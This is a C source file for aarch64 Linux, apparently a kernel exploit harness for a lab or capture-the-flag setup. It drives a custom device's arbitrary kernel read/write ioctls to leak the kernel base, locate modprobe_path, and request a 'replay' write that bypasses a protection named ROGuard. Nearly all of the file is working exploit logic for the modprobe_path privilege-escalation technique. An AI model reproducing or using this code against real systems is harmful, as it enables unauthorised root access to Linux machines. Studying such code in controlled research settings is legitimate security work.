#define _GNU_SOURCE

// aarch64-none-linux-gnu-gcc -O2 -static -I. mte_ctl.c -o mte_ctl
#include <stdio.h>
#include <stdlib.h>
#include <stdbool.h>
#include <stdint.h>
#include <limits.h>
#include <string.h>
#include <errno.h>
#include <fcntl.h>
#include <unistd.h>
#include <sched.h>
#include <sys/ioctl.h>
#include "mte_ex_ioctl.h"
#include "roguard_kernel_layout.h"

static void print_usage(const char *prog)
{
    printf("Usage:\n");
    printf("  %s [--cpu N] rearm\n", prog);
    printf("  %s [--cpu N] <flush_wait_us>\n", prog);
    printf("\n");
    printf("Default:\n");
    printf("  Pins to CPU 4 by default, falling back to CPU 0 if CPU 4 is unavailable.\n");
    printf("\n");
    printf("Examples:\n");
    printf("  %s rearm\n", prog);
    printf("  %s --cpu 4 rearm\n", prog);
    printf("  %s 100\n", prog);
    printf("  %s --cpu 4 100\n", prog);
}

static int do_ioctl(int fd, unsigned long req, void *arg)
{
    if (ioctl(fd, req, arg) < 0) { perror("ioctl"); return -1; }
    return 0;
}

static int parse_u64_arg(const char *s, __u64 *out)
{
    char *end = NULL;
    unsigned long long v = strtoull(s, &end, 0);

    if (!end || *end != '\0')
        return -1;

    *out = (__u64)v;
    return 0;
}

static int parse_i32_arg(const char *s, int *out)
{
    char *end = NULL;
    long v = strtol(s, &end, 0);

    if (!end || *end != '\0' || v < 0 || v > INT32_MAX)
        return -1;

    *out = (int)v;
    return 0;
}

static int pin_to_cpu(int cpu)
{
    cpu_set_t set;
    int saved_errno;

    CPU_ZERO(&set);
    CPU_SET(cpu, &set);

    if (sched_setaffinity(0, sizeof(set), &set) == 0) {
        printf("[*] pinned to CPU %d\n", cpu);
        return 0;
    }

    saved_errno = errno;
    if (cpu == 4) {
        fprintf(stderr,
                "[warn] sched_setaffinity(cpu=%d) failed: %s; falling back to CPU 0\n",
                cpu, strerror(saved_errno));
        CPU_ZERO(&set);
        CPU_SET(0, &set);
        if (sched_setaffinity(0, sizeof(set), &set) == 0) {
            printf("[*] pinned to CPU 0\n");
            return 0;
        }
    }

    perror("sched_setaffinity");
    return -1;
}

static int kread64(int fd, __u64 kaddr, __u64 *out)
{
    struct ex_ioc_data req = {
        .kaddr    = kaddr,
        .len      = 8,
        .user_buf = (__u64)out,
    };
    return do_ioctl(fd, EX_IOC_AAR, &req);
}

static int kwrite64(int fd, __u64 kaddr, __u64 val)
{
    struct ex_ioc_data req = {
        .kaddr    = kaddr,
        .len      = 8,
        .user_buf = val,
    };
    return do_ioctl(fd, EX_IOC_AAW, &req);
}

static int roguard_rearm(int fd)
{
    return do_ioctl(fd, EX_IOC_ROGUARD_REARM, NULL);
}

static int replay_write(int fd, __u64 kaddr, __u64 flush_wait_us)
{
    struct ex_ioc_replay req = {
        .kaddr = kaddr,
        .flush_wait_us = flush_wait_us,
    };

    return do_ioctl(fd, EX_IOC_REPLAY_WRITE, &req);
}

int main(int argc, char **argv)
{
    __u64 value = 0;
    __u64 linear_base = ROGUARD_SHARED_LINEAR_BASE;
    __u64 regoffset_table = linear_base + ROGUARD_SHARED_REGOFFSET_TABLE_OFFSET;
    __u64 kbase;
    __u64 modprobe_path_static;
    int pin_cpu = 4;
    int argi = 1;
    int fd = open("/dev/ex_pti", O_RDWR);
    if (fd < 0) { perror("open"); return 1; }

    if (argc == 4 && !strcmp(argv[1], "--cpu")) {
        if (parse_i32_arg(argv[2], &pin_cpu) < 0) {
            print_usage(argv[0]);
            close(fd);
            return 1;
        }
        argi = 3;
    }

    if (argc - argi != 1) {
        print_usage(argv[0]);
        close(fd);
        return 1;
    }

    if (pin_to_cpu(pin_cpu) < 0) {
        close(fd);
        return 1;
    }

    if (!strcmp(argv[argi], "rearm")) {
        if (roguard_rearm(fd) < 0) {
            close(fd);
            return 1;
        }
        printf("[*] ROGuard re-armed\n");
        close(fd);
        return 0;
    }

    /* Default mode: argv[1] is flush_wait_us for replay against modprobe_path_static. */
    __u64 flush_wait_us = 0;

    if (parse_u64_arg(argv[argi], &flush_wait_us) < 0) {
        print_usage(argv[0]);
        close(fd);
        return 1;
    }

    kread64(fd, regoffset_table, &value);
    printf("[*] original value @ 0x%016llx\n", value);

    kbase = value - ROGUARD_SHARED_KBASE_LEAK_DELTA;
    modprobe_path_static = kbase + ROGUARD_SHARED_MODPROBE_PATH_STATIC_OFFSET;
    printf("[*] kbase @ 0x%016llx\n", kbase);
    printf("[*] modprobe_path_static @ 0x%016llx\n", modprobe_path_static);

    if (replay_write(fd, modprobe_path_static, flush_wait_us) < 0) {
        close(fd);
        return 1;
    }

    printf("[*] replay requested: target=0x%016llx flush_wait_us=%llu\n",
           modprobe_path_static, flush_wait_us);

    close(fd);
    return 0;
}
